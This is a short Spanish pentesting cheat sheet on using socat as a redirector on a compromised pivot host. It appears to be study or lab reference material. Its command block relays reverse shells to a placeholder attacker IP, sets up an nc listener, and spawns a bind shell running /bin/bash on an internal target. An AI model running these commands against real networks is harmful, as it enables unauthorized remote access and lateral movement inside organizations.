---
tags:
  - pivoting
  - socat
---
## Conceptos Clave (TL;DR)

* **socat** es un relay de sockets multipropósito; en pivoting se usa como **redirector** que reenvía tráfico entre dos puntos (p.ej. atacante ↔ pivote ↔ víctima).
* Permite montar un redirector en el pivote para que una **reverse shell** de un host interno llegue hasta nuestro listener, o para exponer un servicio interno.
* Dos escenarios clásicos: redirección para **reverse shell** (el pivote reenvía la conexión entrante hacia el atacante) y para **bind shell** (el pivote reenvía nuestra conexión hacia el puerto bind del target).
* Útil cuando no hay SSH disponible en el pivote pero sí podemos subir el binario de socat.

## Herramientas Clave

* **socat**: Relay TCP/UDP bidireccional.

## Metodología Paso a Paso

### Fase 1: Subir socat al pivote
Transferir el binario de socat al host comprometido que hará de redirector.

### Fase 2: Montar el redirector
Según el caso (reverse o bind), crear el relay que una ambos extremos.

### Fase 3: Conectar
Levantar el listener (reverse) o conectar al redirector (bind) y disparar el payload correspondiente.

## Cheat Sheet de Comandos

```bash
# ---- REVERSE SHELL REDIRECTION ----
# En el PIVOTE: escucha en 8080 y reenvía al atacante:443
socat TCP4-LISTEN:8080,fork TCP4:<ATTACKER_IP>:443
# En el ATACANTE: listener
nc -lvnp 443
# Payload del target interno -> apunta a  pivote:8080

# ---- BIND SHELL REDIRECTION ----
# En el PIVOTE: escucha en 8080 y reenvía al bind del target interno:9001
socat TCP4-LISTEN:8080,fork TCP4:10.10.20.50:9001
# En el ATACANTE: conectar al pivote
nc <PIVOTE_IP> 8080
# En el TARGET interno: bind shell en 9001
#   socat TCP4-LISTEN:9001,fork EXEC:/bin/bash

# fork => permite múltiples conexiones
```

## "Gotchas" y Troubleshooting

* **`fork`**: Sin `fork`, el redirector atiende una sola conexión y muere; incluirlo siempre.
* **Reverse vs bind**: En reverse, el pivote escucha y reenvía hacia el atacante; en bind, el pivote reenvía hacia el puerto del target. Dibujar el flujo antes de montarlo.
* **UDP**: socat soporta `UDP4-LISTEN`/`UDP4` para protocolos UDP (p.ej. tunelizar DNS).
* **Binario estático**: Si el pivote no tiene socat, subir una versión estática compilada acorde a su arquitectura.
